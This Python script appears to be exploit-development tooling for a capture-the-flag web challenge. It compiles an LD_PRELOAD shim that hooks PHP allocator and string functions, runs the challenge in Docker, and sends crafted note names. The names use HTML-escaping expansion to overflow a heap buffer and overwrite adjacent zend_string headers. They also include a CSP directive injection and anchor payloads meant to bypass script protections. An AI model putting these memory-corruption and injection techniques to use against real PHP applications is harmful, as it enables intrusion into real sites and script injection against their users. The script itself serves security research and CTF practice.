#!/usr/bin/env python3
from __future__ import annotations

import collections
import importlib.util
import json
import re
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
WORK = ROOT / "work"
JSON_OUT = ROOT / "89_array_boundary_string_header_probe.json"
TEXT_OUT = ROOT / "89_array_boundary_string_header_probe.out"
PRELOAD_C = WORK / "89_array_boundary_string_header_probe.c"
PRELOAD_SO = WORK / "89_array_boundary_string_header_probe.so"
REMOTE_LOG = "/tmp/codex89_arrayhdr.log"
CONTAINER = "xdd-codex08-arrayhdr"
BASE = "http://127.0.0.1:28080"


def load(name: str, file: str):
    spec = importlib.util.spec_from_file_location(name, ROOT / file)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {file}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


probe72 = load("probe72_for_89", "72_ldpreload_folio_alloc_logger.py")


C_SOURCE = r'''
#define _GNU_SOURCE
#include <dlfcn.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <unistd.h>

static __thread int guard;
static int log_fd = -2;
static unsigned long seq_no;
static void *folio_ptrs[3];
static size_t folio_sizes[3];
static int folio_idx;

static int get_log_fd(void) {
    if (log_fd != -2) return log_fd;
    const char *path = getenv("CODEX89_LOG");
    if (!path || !*path) path = "/tmp/codex89_arrayhdr.log";
    log_fd = syscall(SYS_open, path, O_WRONLY | O_CREAT | O_APPEND, 0666);
    return log_fd;
}

static const char *base_name(const char *s) {
    if (!s) return "?";
    const char *p = strrchr(s, '/');
    return p ? p + 1 : s;
}

static int is_folio_caller(void *caller) {
    Dl_info info;
    memset(&info, 0, sizeof(info));
    if (caller) dladdr(caller, &info);
    return info.dli_fname && strstr(base_name(info.dli_fname), "folio.so");
}

static void write_line(const char *line) {
    int fd = get_log_fd();
    if (fd >= 0 && line) syscall(SYS_write, fd, line, strlen(line));
}

static void hex_dump(char *out, size_t outsz, const unsigned char *p, size_t n) {
    static const char hx[] = "0123456789abcdef";
    if (!outsz) return;
    if (!p || outsz < 3) {
        out[0] = 0;
        return;
    }
    size_t maxn = (outsz - 1) / 2;
    if (n > maxn) n = maxn;
    for (size_t i = 0; i < n; i++) {
        out[i * 2] = hx[p[i] >> 4];
        out[i * 2 + 1] = hx[p[i] & 15];
    }
    out[n * 2] = 0;
}

void *_emalloc(size_t size) {
    static void *(*real_fn)(size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_emalloc");
    void *ret = real_fn ? real_fn(size) : NULL;
    if (!guard) {
        guard = 1;
        if (is_folio_caller(__builtin_return_address(0))) {
            if (folio_idx >= 3) {
                folio_idx = 0;
                memset(folio_ptrs, 0, sizeof(folio_ptrs));
                memset(folio_sizes, 0, sizeof(folio_sizes));
            }
            folio_ptrs[folio_idx] = ret;
            folio_sizes[folio_idx] = size;
            unsigned long seq = __sync_add_and_fetch(&seq_no, 1);
            char line[256];
            snprintf(line, sizeof(line), "seq=%lu kind=folio_alloc idx=%d size=%zu ptr=%p\n", seq, folio_idx + 1, size, ret);
            write_line(line);
            folio_idx++;
        }
        guard = 0;
    }
    return ret;
}

void *add_assoc_str_ex(void *arg, const char *key, size_t key_len, void *str) {
    static void *(*real_fn)(void *, const char *, size_t, void *);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "add_assoc_str_ex");
    if (!guard) {
        guard = 1;
        char keybuf[64];
        size_t kn = key_len < sizeof(keybuf) - 1 ? key_len : sizeof(keybuf) - 1;
        if (key && kn) memcpy(keybuf, key, kn);
        keybuf[kn] = 0;

        unsigned char *p = (unsigned char *)str;
        uint32_t refcount = 0;
        uint32_t type_info = 0;
        uint64_t hval = 0;
        uint64_t len = 0;
        if (p) {
            memcpy(&refcount, p, sizeof(refcount));
            memcpy(&type_info, p + 4, sizeof(type_info));
            memcpy(&hval, p + 8, sizeof(hval));
            memcpy(&len, p + 16, sizeof(len));
        }
        char dump[129];
        size_t dsz = len < 64 ? (size_t)len : 64;
        hex_dump(dump, sizeof(dump), p ? p + 24 : NULL, dsz);

        long d_name = folio_ptrs[0] ? (long)((char *)str - (char *)folio_ptrs[0]) : 0;
        long d_memo = folio_ptrs[1] ? (long)((char *)str - (char *)folio_ptrs[1]) : 0;
        long d_reserve = folio_ptrs[2] ? (long)((char *)str - (char *)folio_ptrs[2]) : 0;
        unsigned long seq = __sync_add_and_fetch(&seq_no, 1);
        char line[2048];
        snprintf(
            line,
            sizeof(line),
            "seq=%lu kind=add key=%s str=%p ref=%u type=0x%08x h=0x%016llx len=%llu "
            "d_name=%ld d_memo=%ld d_reserve=%ld folio_sizes=%zu,%zu,%zu valhex=%s\n",
            seq,
            keybuf,
            str,
            refcount,
            type_info,
            (unsigned long long)hval,
            (unsigned long long)len,
            d_name,
            d_memo,
            d_reserve,
            folio_sizes[0],
            folio_sizes[1],
            folio_sizes[2],
            dump
        );
        write_line(line);
        guard = 0;
    }
    return real_fn ? real_fn(arg, key, key_len, str) : NULL;
}
'''


ADD_RE = re.compile(
    r"seq=(?P<seq>\d+) kind=add key=(?P<key>\S+) str=(?P<str>\S+) ref=(?P<ref>\d+) "
    r"type=0x(?P<type>[0-9a-fA-F]+) h=0x(?P<h>[0-9a-fA-F]+) len=(?P<len>\d+) "
    r"d_name=(?P<d_name>-?\d+) d_memo=(?P<d_memo>-?\d+) d_reserve=(?P<d_reserve>-?\d+) "
    r"folio_sizes=(?P<sizes>[0-9,]+) valhex=(?P<valhex>[0-9a-fA-F]*)"
)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def run(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, cwd=str(ROOT.parents[2]), stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=timeout)


def compile_preload() -> dict:
    WORK.mkdir(exist_ok=True)
    PRELOAD_C.write_text(C_SOURCE)
    p = run(
        [
            "/Users/jeromequeck/CTF/sandbox/box",
            str(ROOT),
            "bash",
            "-lc",
            "gcc -shared -fPIC -O2 -Wall -Wextra -o work/89_array_boundary_string_header_probe.so work/89_array_boundary_string_header_probe.c -ldl",
        ],
        timeout=60,
    )
    if p.returncode != 0 or not PRELOAD_SO.exists():
        raise RuntimeError(f"compile failed\nstdout={p.stdout}\nstderr={p.stderr}")
    return {"stdout": p.stdout, "stderr": p.stderr, "so_size": PRELOAD_SO.stat().st_size}


def req(path: str, data: bytes | None = None, headers: dict[str, str] | None = None, timeout: int = 8) -> tuple[int, dict, bytes]:
    request = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=timeout) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(1_000_000)
    except Exception as exc:
        return 0, {"X-Codex-Error": type(exc).__name__ + ":" + str(exc)}, b""


def docker_exec(script: str, timeout: int = 20) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def start_stack() -> dict:
    for name in [CONTAINER, "xdd-codex08-local"]:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    p = run(
        [
            "docker",
            "run",
            "-d",
            "--name",
            CONTAINER,
            "--platform",
            "linux/amd64",
            "-v",
            f"{PRELOAD_SO}:/tmp/codex89_preload.so:ro",
            "-e",
            "LD_PRELOAD=/tmp/codex89_preload.so",
            "-e",
            f"CODEX89_LOG={REMOTE_LOG}",
            "-e",
            "PRIVATE_RECEIPT=NHNC{codex08_local_receipt_arrayhdr}",
            "-e",
            "STAMP_DIFFICULTY=1",
            "-p",
            "28080:8080",
            "-p",
            "28081:8081",
            probe72.IMAGE,
        ],
        timeout=40,
    )
    if p.returncode != 0:
        raise RuntimeError(f"docker run failed\nstdout={p.stdout}\nstderr={p.stderr}")
    for _ in range(80):
        status, _headers, _body = req("/")
        if status == 200:
            return {"container_id": p.stdout.strip()}
        time.sleep(0.2)
    logs = run(["docker", "logs", CONTAINER], timeout=20)
    raise RuntimeError(f"stack not ready\nstdout={p.stdout}\nstderr={p.stderr}\nlogs={logs.stdout}\nlogerr={logs.stderr}")


def stop_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def clear_log() -> None:
    docker_exec(": > " + REMOTE_LOG + "; chmod 666 " + REMOTE_LOG, timeout=10)


def read_log() -> str:
    return docker_exec("cat " + REMOTE_LOG + " 2>/dev/null || true", timeout=20).stdout


def create_note(name: bytes, memo: bytes, slot: str) -> str:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=" + urllib.parse.quote_from_bytes(memo).encode(),
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, body_bytes = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed status={status} loc={loc!r} body={body_bytes[:200]!r}")
    return loc


def escaped_len(data: bytes) -> int:
    total = 0
    for b in data:
        if b == ord("&"):
            total += 5
        elif b in (ord("<"), ord(">")):
            total += 4
        elif b in (ord('"'), ord("'")):
            total += 6
        else:
            total += 1
    return total


def chunk_size(raw_len: int) -> int:
    return (raw_len + 0x20) & ~7


def aligned_cases() -> list[tuple[str, bytes, dict]]:
    out: list[tuple[str, bytes, dict]] = []
    values = [0x0000, 0x0001, 0x0007, 0x0040, 0x0100, 0x1800, 0x17FF, 0xFFFF]
    targets = {0: "ref_lo", 4: "type_lo", 8: "hash_lo", 16: "len_lo"}
    seen: set[bytes] = set()

    def add(label: str, name: bytes, meta: dict) -> None:
        if name in seen:
            return
        seen.add(name)
        out.append((label, name, meta))

    for q in range(0, 17):
        for pad in range(0, 49):
            prefix = b"'" * q + b"A" * pad
            raw_len = len(prefix) + 2
            p16_out = escaped_len(prefix)
            memo_off = p16_out - (chunk_size(raw_len) - 24)
            if memo_off not in targets:
                continue
            for value in values:
                name = prefix + value.to_bytes(2, "little")
                add(
                    f"{targets[memo_off]}_q{q:02d}_pad{pad:02d}_v{value:04x}",
                    name,
                    {
                        "q": q,
                        "pad": pad,
                        "value": value,
                        "target": targets[memo_off],
                        "memo_off": memo_off,
                        "raw_len": raw_len,
                        "chunk_size": chunk_size(raw_len),
                        "p16_out": p16_out,
                    },
                )

    for label, name in [
        ("known_raw_len1800", b"''''" + (0x1800).to_bytes(2, "little")),
        ("known_raw_len17ff", b"''''" + (0x17FF).to_bytes(2, "little")),
        ("q06_len1800", b"''''''" + (0x1800).to_bytes(2, "little")),
        ("q12_len1800", b"'" * 12 + (0x1800).to_bytes(2, "little")),
        ("q32_short", b"'" * 32 + b"COD3XSS"),
        ("q32_directive", b"'" * 32 + b"A; script-src-elem data:; x"),
    ]:
        add(label, name, {"manual": True})
    return out


def parse_adds(raw: str) -> list[dict]:
    rows = []
    for line in raw.splitlines():
        m = ADD_RE.search(line)
        if not m:
            continue
        d = m.groupdict()
        rows.append(
            {
                "seq": int(d["seq"]),
                "key": d["key"],
                "str": d["str"],
                "ref": int(d["ref"]),
                "type": int(d["type"], 16),
                "h": int(d["h"], 16),
                "len": int(d["len"]),
                "d_name": int(d["d_name"]),
                "d_memo": int(d["d_memo"]),
                "d_reserve": int(d["d_reserve"]),
                "folio_sizes": [int(x) for x in d["sizes"].split(",")],
                "valhex": d["valhex"],
            }
        )
    return rows


def main() -> int:
    probe72.ensure_dist_and_image()
    compile_info = compile_preload()
    start_info = start_stack()
    results = []
    try:
        cases = aligned_cases()
        for idx, (label, name, meta) in enumerate(cases):
            loc = create_note(name, b"", f"codex89-{idx:03d}")
            clear_log()
            carry = f"C89-{label}<a id='codex89_{idx}' href='/drop.php?slot=codex89'>x</a>"
            status, headers, body = req(loc + "&" + urllib.parse.urlencode({"carry": carry}), timeout=6)
            raw = read_log()
            log_path = WORK / f"89_arrayhdr_{idx:03d}_{label[:60]}.log"
            log_path.write_text(raw)
            text = body.decode("utf-8", "replace")
            csp = headers.get("Content-Security-Policy", "")
            adds = parse_adds(raw)
            by_key = {a["key"]: a for a in adds}
            results.append(
                {
                    "label": label,
                    "meta": meta,
                    "name_len": len(name),
                    "escaped_len": escaped_len(name),
                    "status": status,
                    "error": headers.get("X-Codex-Error"),
                    "body_len": len(body),
                    "normal_nonce": bool(re.search(r"script-src 'nonce-[0-9a-f]{32}'", csp)),
                    "body_has_carry": "C89-" in text,
                    "body_has_anchor": f"codex89_{idx}" in text,
                    "body_has_script": "<script" in text.lower(),
                    "memo_window": (re.search(r'<section class="memo">(.*?)</section>', text, re.S) or [None, ""])[1][:500],
                    "add_assoc": by_key,
                    "log_path": str(log_path.relative_to(ROOT)),
                }
            )
    finally:
        stop_stack()

    interesting = []
    for r in results:
        memo = r["add_assoc"].get("memo", {})
        reserve = r["add_assoc"].get("reserve", {})
        if r["status"] != 200 or not r["normal_nonce"] or r["body_has_anchor"] or r["body_has_script"]:
            interesting.append(r)
            continue
        if memo.get("len") not in (0, 9) or reserve.get("len") != 255:
            interesting.append(r)

    summary = {
        "compile": compile_info,
        "start": start_info,
        "case_count": len(results),
        "status_counts": dict(collections.Counter(str(r["status"]) for r in results)),
        "interesting_count": len(interesting),
        "interesting": interesting[:80],
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))
    lines = [
        "# array boundary zend_string header probe",
        f"case_count={len(results)} status_counts={summary['status_counts']} interesting_count={len(interesting)}",
    ]
    for r in interesting[:50]:
        memo = r["add_assoc"].get("memo", {})
        reserve = r["add_assoc"].get("reserve", {})
        lines.append(
            f"{r['label']}: status={r['status']} err={r['error']} normal_nonce={r['normal_nonce']} "
            f"body_anchor={r['body_has_anchor']} body_script={r['body_has_script']} "
            f"memo_len={memo.get('len')} memo_type=0x{memo.get('type', 0):08x} memo_ref={memo.get('ref')} "
            f"reserve_len={reserve.get('len')} log={r['log_path']}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
